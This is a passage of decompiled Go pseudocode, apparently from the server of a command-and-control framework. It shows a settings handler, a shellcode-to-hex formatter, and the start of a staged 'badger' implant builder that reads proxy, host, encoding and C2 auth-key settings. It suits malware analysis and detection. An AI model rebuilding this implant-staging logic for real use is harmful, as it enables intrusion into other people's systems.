  {
    v71 = a1;
    v72 = a2;
    v73 = a3;
    runtime.morestack_noctxt(a1);
    a1 = v71;
    a2 = v72;
    a3 = v73;
  }
  v69 = a2;
  v68 = a3;
  v57 = a1;
  v59 = runtime.makemap_small(a1);
  v4 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v59, "access", 6);
  *v4 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v5 = (void *)v4[1];
    *runtime.gcWriteBarrier1() = v5;
  }
  v4[1] = &unk_B2D6C8;
  v6 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v59, "status", 6);
  *v6 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v7 = (void *)v6[1];
    *runtime.gcWriteBarrier1() = v7;
  }
  v6[1] = &unk_B2D6C8;
  v67 = runtime.convT64(v57);
  v8 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v59, "task", 4);
  *v8 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v10 = runtime.gcWriteBarrier2();
    v9 = v67;
    *v10 = (void *)v67;
    v10[1] = (void *)v8[1];
  }
  else
  {
    v9 = v67;
  }
  v8[1] = v9;
  v11 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v59, "edit", 4);
  *v11 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v12 = (void *)v11[1];
    *runtime.gcWriteBarrier1() = v12;
  }
  v11[1] = &unk_B2D6C0;
  v74 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v68, "bgrlist", 7);
  if ( v74._1 != 0 )
  {
    v55 = *(_QWORD *)v74._0;
    v64 = *(void **)(v74._0 + 8LL);
    v13 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v59, "bgrlist", 7);
    *v13 = v55;
    if ( dword_B89DB0 != 0 )
    {
      v15 = runtime.gcWriteBarrier2();
      v14 = v64;
      *v15 = v64;
      v15[1] = (void *)v13[1];
    }
    else
    {
      v14 = v64;
    }
    v13[1] = v14;
  }
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
  v75 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v68, "edit", 4);
  if ( v75._1 != 0 )
  {
    if ( *(RTYPE **)v75._0 != &RTYPE_bool )
      runtime.panicdottypeE(*(_QWORD *)v75._0, &RTYPE_bool, &`RTYPE_interface {}`);
    if ( **(_BYTE **)(v75._0 + 8LL) != 0 )
    {
      v16 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v59, "edit", 4);
      *v16 = &RTYPE_bool;
      if ( dword_B89DB0 != 0 )
      {
        v17 = (void *)v16[1];
        *runtime.gcWriteBarrier1() = v17;
      }
      v16[1] = &unk_B2D6C8;
      v18 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v68, "config_name", 11);
      if ( *(RTYPE **)v18 == &RTYPE_string )
      {
        v19 = *(__int64 **)(v18 + 8);
        v66 = *v19;
        v58 = v19[1];
        v20 = (__int64 *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B59108, v66, v58);
        v56 = *v20;
        v65 = (void *)v20[1];
        v21 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v59, v66, v58);
        *v21 = v56;
        if ( dword_B89DB0 != 0 )
        {
          v23 = runtime.gcWriteBarrier2();
          v22 = v65;
          *v23 = v65;
          v23[1] = (void *)v21[1];
        }
        else
        {
          v22 = v65;
        }
        v21[1] = v22;
      }
      memset(v70, 0, 96);
      runtime.mapiterinit(&`RTYPE_map[string]interface {}`, qword_B59108, v70);
      v24 = 0;
      v25 = 0;
      for ( i = 0; ; i = v50 )
      {
        if ( v70[0] == 0 )
        {
          v67 = runtime.convTslice(v25, i, v24);
          v46 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v59, "profile_list", 12);
          *v46 = &`RTYPE_[]string`;
          if ( dword_B89DB0 != 0 )
          {
            v48 = runtime.gcWriteBarrier2();
            v47 = v67;
            *v48 = (void *)v67;
            v48[1] = (void *)v46[1];
          }
          else
          {
            v47 = v67;
          }
          v46[1] = v47;
          goto LABEL_30;
        }
        if ( *(RTYPE **)v70[1] != &`RTYPE_map[string]interface {}` )
          runtime.panicdottypeE(*(_QWORD *)v70[1], &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
        v54 = *(_QWORD *)(v70[0] + 8LL);
        v63 = *(void **)v70[0];
        v62 = v25;
        v53 = v24;
        v51 = i;
        v76 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, *(_QWORD *)(v70[1] + 8LL), "type", 4);
        if ( v76._1 != 0 )
        {
          if ( *(RTYPE **)v76._0 != &RTYPE_string )
            runtime.panicdottypeE(*(_QWORD *)v76._0, &RTYPE_string, &`RTYPE_interface {}`);
          v37 = *(__int64 **)(v76._0 + 8LL);
          v38 = v37[1];
          v39 = *v37;
          if ( v38 != 4 || *(_DWORD *)v39 != 1347703880 )
          {
            if ( v38 != 3 )
            {
              v40 = v53;
              v42 = v51;
              v41 = v62;
              goto LABEL_42;
            }
            if ( *(_WORD *)v39 != 20292 )
            {
              v40 = v53;
              v42 = v51;
              v41 = v62;
              goto LABEL_42;
            }
            if ( *(_BYTE *)(v39 + 2) != 72 )
            {
              v40 = v53;
              v42 = v51;
              v41 = v62;
              goto LABEL_42;
            }
          }
          v40 = v53;
          if ( v53 < v51 + 1 )
          {
            v41 = runtime.growslice(1, &RTYPE_string);
          }
          else
          {
            v41 = v62;
            v42 = v51 + 1;
          }
          v43 = 16 * (v42 - 1);
          *(_QWORD *)(v41 + v43 + 8) = v54;
          if ( dword_B89DB0 != 0 )
          {
            v45 = runtime.gcWriteBarrier2();
            v44 = v63;
            *v45 = v63;
            v45[1] = *(void **)(v41 + v43);
          }
          else
          {
            v44 = v63;
          }
          *(_QWORD *)(v41 + v43) = v44;
        }
        else
        {
          v40 = v53;
          v42 = v51;
          v41 = v62;
        }
LABEL_42:
        v52 = v40;
        v50 = v42;
        v62 = v41;
        runtime.mapiternext(v70);
        v24 = v52;
        v25 = v62;
      }
    }
    v61 = runtime.makemap_small(v75._0);
    memset(v70, 0, 96);
    runtime.mapiterinit(&`RTYPE_map[string]interface {}`, qword_B59108, v70);
    while ( v70[0] != 0 )
    {
      v49 = *(_QWORD *)v70[1];
      v29 = *(_QWORD *)v70[0];
      v30 = *(_QWORD *)(v70[0] + 8LL);
      v60 = *(void **)(v70[1] + 8LL);
      v31 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v61, v29, v30);
      *v31 = v49;
      if ( dword_B89DB0 != 0 )
      {
        v33 = runtime.gcWriteBarrier2();
        v32 = v60;
        *v33 = v60;
        v33[1] = (void *)v31[1];
      }
      else
      {
        v32 = v60;
      }
      v31[1] = v32;
      runtime.mapiternext(v70);
    }
    v34 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v59, "payload_config", 14);
    *v34 = &`RTYPE_map[string]interface {}`;
    if ( dword_B89DB0 != 0 )
    {
      v36 = runtime.gcWriteBarrier2();
      v35 = v61;
      *v36 = (void *)v61;
      v36[1] = (void *)v34[1];
    }
    else
    {
      v35 = v61;
    }
    v34[1] = v35;
  }
LABEL_30:
  v27 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( (_DWORD)v27 != 0 )
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v27);
  return main.write_websocket(v69, v59);
}


/* ---- main.convert_shellcode  @ ./brute_listener_api.go:3431  ---- */
// main.convert_shellcode
_2__QWORDs __golang main.convert_shellcode(__int64 a1, __int64 a2, __int64 a3, __int64 a4)
{
  __int64 v4; // r14
  __int64 v5; // rcx
  __int64 v6; // rdx
  __int64 v7; // rsi
  __int64 v8; // rcx
  __int64 v9; // rdx
  __int64 v10; // rsi
  __int64 v11; // rax
  __int64 v12; // rcx
  __int64 v15; // rdx
  __int64 v16; // rdx
  __int64 v17; // [rsp+0h] [rbp-38h]
  __int64 v18; // [rsp+8h] [rbp-30h]
  __int64 v19; // [rsp+10h] [rbp-28h]
  __int64 v20; // [rsp+10h] [rbp-28h]
  __int64 v21; // [rsp+18h] [rbp-20h]
  __int64 v22; // [rsp+18h] [rbp-20h]
  _QWORD v23[2]; // [rsp+20h] [rbp-18h] BYREF
  _UNKNOWN *retaddr; // [rsp+38h] [rbp+0h] BYREF
  __int64 v25; // [rsp+40h] [rbp+8h]
  __int64 v26; // [rsp+40h] [rbp+8h]
  __int64 v27; // [rsp+48h] [rbp+10h]
  __int64 v28; // [rsp+48h] [rbp+10h]
  __int64 v29; // [rsp+50h] [rbp+18h]
  __int64 v30; // [rsp+58h] [rbp+20h]
  _2__QWORDs v31; // 0:kr00_16.16
  _2__QWORDs v32; // 0:kr10_16.16
  _2__QWORDs v33; // 0:kr20_16.16
  _2__QWORDs v34; // 0:kr30_16.16
  _2__QWORDs result; // 0:rax.8,8:rbx.8

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v4 + 16) )
  {
    v26 = a1;
    v28 = a2;
    v29 = a3;
    v30 = a4;
    runtime.morestack_noctxt(a1);
    a1 = v26;
    a2 = v28;
    a3 = v29;
    a4 = v30;
  }
  v25 = a1;
  v27 = a2;
  if ( a4 != 0 )
  {
    if ( a4 == 1 )
    {
      v8 = 0;
      v9 = 0;
      v10 = 0;
      while ( a2 > v8 )
      {
        v21 = v10;
        v19 = v9;
        v17 = v8;
        *(_OWORD *)v23 = 0;
        v15 = *(unsigned __int8 *)(v8 + a1);
        v23[0] = &RTYPE_uint8;
        v23[1] = (char *)&unk_B2D6C0 + 8 * v15;
        v31 = fmt.Sprintf(", 0x%02x,", 9, v23, 1, 1);
        v32 = runtime.concatstring2(0, v21, v19, v31._0, v31._1);
        v8 = v17 + 1;
        v9 = v32._1;
        v10 = v32._0;
        a1 = v25;
        a2 = v27;
      }
      if ( v9 == 0 )
        runtime.panicSliceB(1, a2);
      v11 = v9 - 1;
      v12 = v10 + (((1 - v9) >> 63) & 1);
    }
    else
    {
      v11 = 0;
      v12 = 0;
    }
  }
  else
  {
    v5 = 0;
    v6 = 0;
    v7 = 0;
    while ( a2 > v5 )
    {
      v18 = v5;
      v22 = v7;
      v20 = v6;
      *(_OWORD *)v23 = 0;
      v16 = *(unsigned __int8 *)(a1 + v5);
      v23[0] = &RTYPE_uint8;
      v23[1] = (char *)&unk_B2D6C0 + 8 * v16;
      v33 = fmt.Sprintf("\\x%02x", 6, v23, 1, 1);
      v34 = runtime.concatstring2(0, v22, v20, v33._0, v33._1);
      v5 = v18 + 1;
      v6 = v34._1;
      v7 = v34._0;
      a1 = v25;
      a2 = v27;
    }
    v11 = v6;
    v12 = v7;
  }
  result._1 = v11;
  result._0 = v12;
  return result;
}


/* ---- main.br_stage_builder  @ ./brute_listener_api.go:3446  ---- */
// main.br_stage_builder
_4__QWORDs __golang main.br_stage_builder(__int64 a1, __int64 a2, __int64 a3)
{
  __int64 v3; // r14
  _QWORD *v4; // rax
  _QWORD *v5; // rax
  __int64 *v6; // rdx
  _QWORD *v7; // rax
  __int64 *v8; // rdx
  __int64 *v9; // rdx
  __int64 v10; // rsi
  __int64 v11; // rdx
  __int64 *v12; // rdx
  __int64 v13; // rsi
  __int64 v14; // rdx
  __int64 *v15; // rdx
  __int64 v16; // rsi
  __int64 v17; // rdx
  __int64 *v18; // rdx
  __int64 v19; // rsi
  __int64 v20; // rdx
  __int64 *v21; // rdx
  __int64 v22; // rsi
  __int64 v23; // rdx
  __int64 *v24; // rdx
  __int64 v25; // rsi
  __int64 v26; // rdx
  __int64 *v27; // rdx
  __int64 v28; // rsi
  __int64 v29; // rdx
  __int64 *v30; // rdx
  __int64 v31; // rsi
  __int64 v32; // rdx
  __int64 v33; // rax
  __int16 *v34; // rcx
  __int16 *v35; // rdx
  __int64 v36; // rax
  __int64 *v37; // rdx
  __int64 v38; // rsi
  __int64 v39; // rdx
  __int64 *v40; // rdx
  __int64 *v41; // rdx
  __int64 v42; // rsi
  __int64 v43; // rdx
  __int64 *v44; // rdx
  __int64 v45; // rsi
  __int64 v46; // rdx
  __int64 v47; // rdx
  __int64 *v48; // rdx
  __int64 v49; // rsi
  __int64 v50; // rdx
  __int64 *v51; // rdx
  __int64 v52; // rsi
  __int64 v53; // rdx
  __int64 v54; // rax
  _QWORD *v55; // rbx
  _QWORD *v56; // rdx
  __int64 v57; // r10
  _QWORD *v58; // rax
  __int64 v59; // rbx
  __int64 v60; // r9
  _BYTE *v61; // r8
  __int64 v63; // rdx
  __int64 v64; // rbx
  __int64 v65; // rax
  __int64 i; // rcx
  __int64 v67; // rax
  __int64 v68; // rax
  __int64 v69; // rcx
  __int64 v70; // rdx
  __int64 v71; // rbx
  __int64 v72; // rax
  __int64 v73; // rcx
  __int64 v78; // rsi
  __int64 v79; // rbx
  __int64 v80; // rbx
  __int64 v81; // rdx
  __int64 v82; // rdx
  _DWORD *v83; // r10
  _QWORD *v84; // rax
  __int64 *v85; // rax
  _QWORD *v86; // rax
  __int64 *v87; // rax
  _QWORD *v88; // rax
  __int64 *v89; // rax
  _QWORD *v90; // rax
  __int64 *v91; // rax
  __int64 v92; // rdx
  unsigned __int64 v93; // rax
  __int64 v94; // rbx
  char v95; // dl
  char v96; // al
  __int64 v97; // rsi
  __int64 v98; // rax
  __int64 v99; // rbx
  __int64 v100; // rax
  __int64 v101; // rcx
  __int64 v102; // [rsp+58h] [rbp-5E0h]
  __int64 v103; // [rsp+60h] [rbp-5D8h]
  __int64 v104; // [rsp+78h] [rbp-5C0h]
  __int64 v105; // [rsp+80h] [rbp-5B8h]
  __int64 v106; // [rsp+88h] [rbp-5B0h]
  __int64 v107; // [rsp+90h] [rbp-5A8h] BYREF
  __int64 v108; // [rsp+98h] [rbp-5A0h]
  __int64 v109; // [rsp+A0h] [rbp-598h]
  __int64 v110; // [rsp+A8h] [rbp-590h]
  __int64 v111; // [rsp+B0h] [rbp-588h]
  __int64 v112; // [rsp+B8h] [rbp-580h]
  __int64 v113; // [rsp+C0h] [rbp-578h]
  __int64 v114; // [rsp+C8h] [rbp-570h]
  __int64 v115; // [rsp+D0h] [rbp-568h]
  __int64 v116; // [rsp+D8h] [rbp-560h]
  __int64 v117; // [rsp+E0h] [rbp-558h]
  __int64 v118; // [rsp+E8h] [rbp-550h]
  __int64 v119; // [rsp+F0h] [rbp-548h]
  __int64 v120; // [rsp+F8h] [rbp-540h]
  __int64 v121; // [rsp+100h] [rbp-538h]
  __int64 v122; // [rsp+108h] [rbp-530h]
  __int64 v123; // [rsp+110h] [rbp-528h]
  __int64 v124; // [rsp+118h] [rbp-520h]
  __int64 v125; // [rsp+120h] [rbp-518h]
  __int64 v126; // [rsp+128h] [rbp-510h]
  __int64 v127; // [rsp+130h] [rbp-508h]
  char v128[32]; // [rsp+138h] [rbp-500h] BYREF
  char v129[32]; // [rsp+158h] [rbp-4E0h] BYREF
  char v130[32]; // [rsp+178h] [rbp-4C0h] BYREF
  char v131[32]; // [rsp+198h] [rbp-4A0h] BYREF
  char v132[32]; // [rsp+1B8h] [rbp-480h] BYREF
  char v133[32]; // [rsp+1D8h] [rbp-460h] BYREF
  char v134[32]; // [rsp+1F8h] [rbp-440h] BYREF
  char v135[32]; // [rsp+218h] [rbp-420h] BYREF
  char v136[32]; // [rsp+238h] [rbp-400h] BYREF
  char v137[32]; // [rsp+258h] [rbp-3E0h] BYREF
  char v138[32]; // [rsp+278h] [rbp-3C0h] BYREF
  char v139[32]; // [rsp+298h] [rbp-3A0h] BYREF
  char v140[32]; // [rsp+2B8h] [rbp-380h] BYREF
  char v141[32]; // [rsp+2D8h] [rbp-360h] BYREF
  __int64 v142; // [rsp+2F8h] [rbp-340h]
  __int64 v143; // [rsp+300h] [rbp-338h]
  __int64 v144; // [rsp+308h] [rbp-330h]
  __int64 v145; // [rsp+310h] [rbp-328h]
  __int64 v146; // [rsp+318h] [rbp-320h]
  __int64 v147; // [rsp+320h] [rbp-318h]
  __int16 *v148; // [rsp+328h] [rbp-310h]
  __int64 v149; // [rsp+330h] [rbp-308h]
  __int64 v150; // [rsp+338h] [rbp-300h]
  __int64 v151; // [rsp+340h] [rbp-2F8h]
  __int64 v152; // [rsp+348h] [rbp-2F0h]
  __int64 v153; // [rsp+350h] [rbp-2E8h]
  __int64 v154; // [rsp+358h] [rbp-2E0h]
  __int64 v155; // [rsp+360h] [rbp-2D8h]
  __int64 v156; // [rsp+368h] [rbp-2D0h]
  __int64 v157; // [rsp+370h] [rbp-2C8h]
  __int16 *v158; // [rsp+378h] [rbp-2C0h]
  __int64 v159; // [rsp+380h] [rbp-2B8h]
  __int64 v160; // [rsp+388h] [rbp-2B0h]
  __int64 v161; // [rsp+390h] [rbp-2A8h]
  __int64 v162; // [rsp+398h] [rbp-2A0h]
  __int64 v163; // [rsp+3A0h] [rbp-298h]
  __int64 v164; // [rsp+3A8h] [rbp-290h]
  __int64 v165; // [rsp+3B0h] [rbp-288h]
  __int64 v166; // [rsp+3B8h] [rbp-280h]
  __int64 v167; // [rsp+3C0h] [rbp-278h]
  __int64 v168; // [rsp+3C8h] [rbp-270h]
  _QWORD v169[12]; // [rsp+3D0h] [rbp-268h] BYREF
  _2__QWORDs v170[32]; // [rsp+430h] [rbp-208h] BYREF
  __int64 v171; // [rsp+640h] [rbp+8h]
  __int64 v172; // [rsp+640h] [rbp+8h]
  __int64 v173; // [rsp+648h] [rbp+10h]
  __int64 v174; // [rsp+648h] [rbp+10h]
  __int64 v175; // [rsp+650h] [rbp+18h]
  _2__QWORDs v176; // 0:kr20_16.16
  __QWORD__BYTE v177; // 0:kr30_16.16
  __QWORD__BYTE v178; // 0:kr40_16.16
  __QWORD__BYTE v179; // 0:kr50_16.16
  __QWORD__BYTE v180; // 0:kr60_16.16
  __QWORD__BYTE v181; // 0:kr70_16.16
  __QWORD__BYTE v182; // 0:kr80_16.16
  __QWORD__BYTE v183; // 0:kr90_16.16
  __QWORD__BYTE v184; // 0:krA0_16.16
  __QWORD__BYTE v185; // 0:krB0_16.16
  __QWORD__BYTE v186; // 0:krC0_16.16
  __QWORD__BYTE v187; // 0:krD0_16.16
  __QWORD__BYTE v188; // 0:krE0_16.16
  __QWORD__BYTE v189; // 0:krF0_16.16
  __QWORD__BYTE v190; // 0:kr100_16.16
  __QWORD__BYTE v191; // 0:kr110_16.16
  __QWORD__BYTE v192; // 0:kr120_16.16
  _2__QWORDs v193; // 0:kr130_16.16
  _2__QWORDs v194; // 0:kr140_16.16
  __QWORD__BYTE v195; // 0:kr150_16.16
  _2__QWORDs v196; // 0:kr180_16.16
  _2__QWORDs v197; // 0:kr190_16.16
  _2__QWORDs v198; // 0:kr1E0_16.16
  _2__QWORDs v199; // 0:kr1F0_16.16
  _2__QWORDs v200; // 0:kr240_16.16
  _2__QWORDs v201; // 0:kr2F0_16.16
  _2__QWORDs v202; // 0:kr310_16.16
  _2__QWORDs v203; // 0:kr320_16.16
  _2__QWORDs v204; // 0:kr390_16.16
  _2__QWORDs v205; // 0:kr3B0_16.16
  _2__QWORDs v206; // 0:kr3C0_16.16
  _2__QWORDs v207; // 0:kr400_16.16
  _2__QWORDs v208; // 0:kr440_16.16
  _2__QWORDs v209; // 0:kr450_16.16
  _3__QWORDs v210; // 0:kr160_24.24
  _3__QWORDs v211; // 0:kr1A0_24.24
  _3__QWORDs v212; // 0:kr1C8_24.24
  _3__QWORDs v213; // 0:kr200_24.24
  _3__QWORDs v214; // 0:kr228_24.24
  _3__QWORDs v215; // 0:kr260_24.24
  _3__QWORDs v216; // 0:kr288_24.24
  _3__QWORDs v217; // 0:kr3E0_24.24
  _3__QWORDs v218; // 0:kr420_24.24
  _8__QWORDs__DWORD v219; // 0:kr2A0_72.72
  _8__QWORDs__DWORD v220; // 0:kr340_72.72
  _4__QWORDs result; // 0:rax.8,8:rbx.8,16:rcx.8,24:rdi.8

  while ( (unsigned __int64)&v107 <= *(_QWORD *)(v3 + 16) )
  {
    v172 = a1;
    v174 = a2;
    v175 = a3;
    runtime.morestack_noctxt(a1);
    a1 = v172;
    a2 = v174;
    a3 = v175;
  }
  v168 = a3;
  v171 = a1;
  v173 = a2;
  v4 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, a3, "profile", 7);
  if ( (RTYPE *)*v4 != &`RTYPE_map[string]interface {}` )
    runtime.panicdottypeE(*v4, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
  v167 = v4[1];
  if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v168, "arch", 4)._1 == 0 )
  {
    v72 = 0;
    v73 = 0;
    v70 = 0;
    v71 = 0;
LABEL_108:
    result._3 = v72;
    result._0 = v71;
    result._1 = v73;
    result._2 = v70;
    return result;
  }
  v5 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v168, "arch", 4);
  if ( (RTYPE *)*v5 != &RTYPE_string )
    runtime.panicdottypeE(*v5, &RTYPE_string, &`RTYPE_interface {}`);
  v6 = (__int64 *)v5[1];
  v143 = *v6;
  v103 = v6[1];
  if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v168, &unk_84C156, 3)._1 == 0 )
  {
    v68 = 0;
    v69 = 0;
    v70 = 0;
    v71 = 0;
LABEL_109:
    v78 = v68;
    v72 = v69;
    v73 = v78;
    goto LABEL_108;
  }
  v7 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v168, &unk_84C156, 3);
  if ( (RTYPE *)*v7 != &RTYPE_string )
    runtime.panicdottypeE(*v7, &RTYPE_string, &`RTYPE_interface {}`);
  v8 = (__int64 *)v7[1];
  v142 = *v8;
  v102 = v8[1];
  v176 = runtime.concatstring4(0, v143, v103, " staged badger generated for '", 30, v171, v173, "' saved to ", 11);
  v162 = v176._0;
  v120 = v176._1;
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
  v177 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v167, "proxy", 5);
  if ( v177._1 != 0 )
  {
    if ( *(RTYPE **)v177._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v177._0, &RTYPE_string, &`RTYPE_interface {}`);
    v9 = *(__int64 **)(v177._0 + 8LL);
    v10 = *v9;
    v11 = v9[1];
  }
  else
  {
    v11 = 0;
    v10 = 0;
  }
  v110 = v11;
  v152 = v10;
  v178 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v167, "proxy_user", 10);
  if ( v178._1 != 0 )
  {
    if ( *(RTYPE **)v178._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v178._0, &RTYPE_string, &`RTYPE_interface {}`);
    v12 = *(__int64 **)(v178._0 + 8LL);
    v13 = *v12;
    v14 = v12[1];
  }
  else
  {
    v14 = 0;
    v13 = 0;
  }
  v108 = v14;
  v150 = v13;
  v179 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v167, "proxy_pass", 10);
  if ( v179._1 != 0 )
  {
    if ( *(RTYPE **)v179._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v179._0, &RTYPE_string, &`RTYPE_interface {}`);
    v15 = *(__int64 **)(v179._0 + 8LL);
    v16 = *v15;
    v17 = v15[1];
  }
  else
  {
    v17 = 0;
    v16 = 0;
  }
  v109 = v17;
  v151 = v16;
  v180 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v167, "prepend", 7);
  if ( v180._1 != 0 )
  {
    if ( *(RTYPE **)v180._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v180._0, &RTYPE_string, &`RTYPE_interface {}`);
    v18 = *(__int64 **)(v180._0 + 8LL);
    v19 = *v18;
    v20 = v18[1];
  }
  else
  {
    v20 = 0;
    v19 = 0;
  }
  v112 = v20;
  v154 = v19;
  v181 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v167, "append", 6);
  if ( v181._1 != 0 )
  {
    if ( *(RTYPE **)v181._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v181._0, &RTYPE_string, &`RTYPE_interface {}`);
    v21 = *(__int64 **)(v181._0 + 8LL);
    v22 = *v21;
    v23 = v21[1];
  }
  else
  {
    v23 = 0;
    v22 = 0;
  }
  v119 = v23;
  v161 = v22;
  v182 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v167, "prepend_response", 16);
  if ( v182._1 != 0 )
  {
    if ( *(RTYPE **)v182._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v182._0, &RTYPE_string, &`RTYPE_interface {}`);
    v24 = *(__int64 **)(v182._0 + 8LL);
    v25 = *v24;
    v26 = v24[1];
  }
  else
  {
    v26 = 0;
    v25 = 0;
  }
  v111 = v26;
  v153 = v25;
  v183 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v167, "append_response", 15);
  if ( v183._1 != 0 )
  {
    if ( *(RTYPE **)v183._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v183._0, &RTYPE_string, &`RTYPE_interface {}`);
    v27 = *(__int64 **)(v183._0 + 8LL);
    v28 = *v27;
    v29 = v27[1];
  }
  else
  {
    v29 = 0;
    v28 = 0;
  }
  v118 = v29;
  v160 = v28;
  v184 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v167, "data_encoding", 13);
  if ( v184._1 != 0 )
  {
    if ( *(RTYPE **)v184._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v184._0, &RTYPE_string, &`RTYPE_interface {}`);
    v30 = *(__int64 **)(v184._0 + 8LL);
    v31 = v30[1];
    v32 = *v30;
    if ( v31 != 6 )
      goto LABEL_46;
    if ( *(_DWORD *)v32 == 1702060354 && *(_WORD *)(v32 + 4) == 13366 )
    {
      v33 = 1;
      v34 = L"0";
      goto LABEL_54;
    }
    if ( *(_DWORD *)v32 == 1702060354 && *(_WORD *)(v32 + 4) == 12851 )
    {
      v33 = 1;
      v34 = (__int16 *)&unk_90EFF8;
    }
    else
    {
LABEL_46:
      if ( v31 == 3 )
      {
        if ( *(_WORD *)v32 == 25928 )
        {
          if ( *(_BYTE *)(v32 + 2) == 120 )
          {
            v33 = 1;
            v34 = (__int16 *)&unk_90F000;
          }
          else
          {
            v33 = 0;
            v34 = nullptr;
          }
        }
        else
        {
          v33 = 0;
          v34 = nullptr;
        }
      }
      else
      {
        v33 = 0;
        v34 = nullptr;
      }
    }
  }
  else
  {
    v33 = 0;
    v34 = nullptr;
  }
LABEL_54:
  v116 = v33;
  v158 = v34;
  v185 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v167, &unk_84C0FF, 3);
  if ( v185._1 != 0 )
  {
    if ( *(RTYPE **)v185._0 != &RTYPE_bool )
      runtime.panicdottypeE(*(_QWORD *)v185._0, &RTYPE_bool, &`RTYPE_interface {}`);
    v35 = L"0";
    if ( **(_BYTE **)(v185._0 + 8LL) != 0 )
      v35 = (__int16 *)&unk_90EFF8;
    v36 = 1;
  }
  else
  {
    v36 = 0;
    v35 = nullptr;
  }
  v106 = v36;
  v148 = v35;
  v186 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v167, "rotational_host", 15);
  if ( v186._1 != 0 )
  {
    if ( *(RTYPE **)v186._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v186._0, &RTYPE_string, &`RTYPE_interface {}`);
    v37 = *(__int64 **)(v186._0 + 8LL);
    v38 = *v37;
    v39 = v37[1];
  }
  else
  {
    v187 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v167, "host", 4);
    if ( v187._1 != 0 )
    {
      if ( *(RTYPE **)v187._0 != &RTYPE_string )
        runtime.panicdottypeE(*(_QWORD *)v187._0, &RTYPE_string, &`RTYPE_interface {}`);
      v40 = *(__int64 **)(v187._0 + 8LL);
      v38 = *v40;
      v39 = v40[1];
    }
    else
    {
      v39 = 0;
      v38 = 0;
    }
  }
  v114 = v39;
  v156 = v38;
  v188 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v167, "port", 4);
  if ( v188._1 != 0 )
  {
    if ( *(RTYPE **)v188._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v188._0, &RTYPE_string, &`RTYPE_interface {}`);
    v41 = *(__int64 **)(v188._0 + 8LL);
    v42 = *v41;
    v43 = v41[1];
  }
  else
  {
    v43 = 0;
    v42 = 0;
  }
  v113 = v43;
  v155 = v42;
  v189 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v167, "useragent", 9);
  if ( v189._1 != 0 )
  {
    if ( *(RTYPE **)v189._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v189._0, &RTYPE_string, &`RTYPE_interface {}`);
    v44 = *(__int64 **)(v189._0 + 8LL);
    v45 = *v44;
    v46 = v44[1];
  }
  else
  {
    v46 = 0;
    v45 = 0;
  }
  v104 = v46;
  v146 = v45;
  v190 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v167, "c2_authkeys", 11);
  if ( v190._1 != 0 )
  {
    if ( *(RTYPE **)v190._0 != &`RTYPE_[]string` )
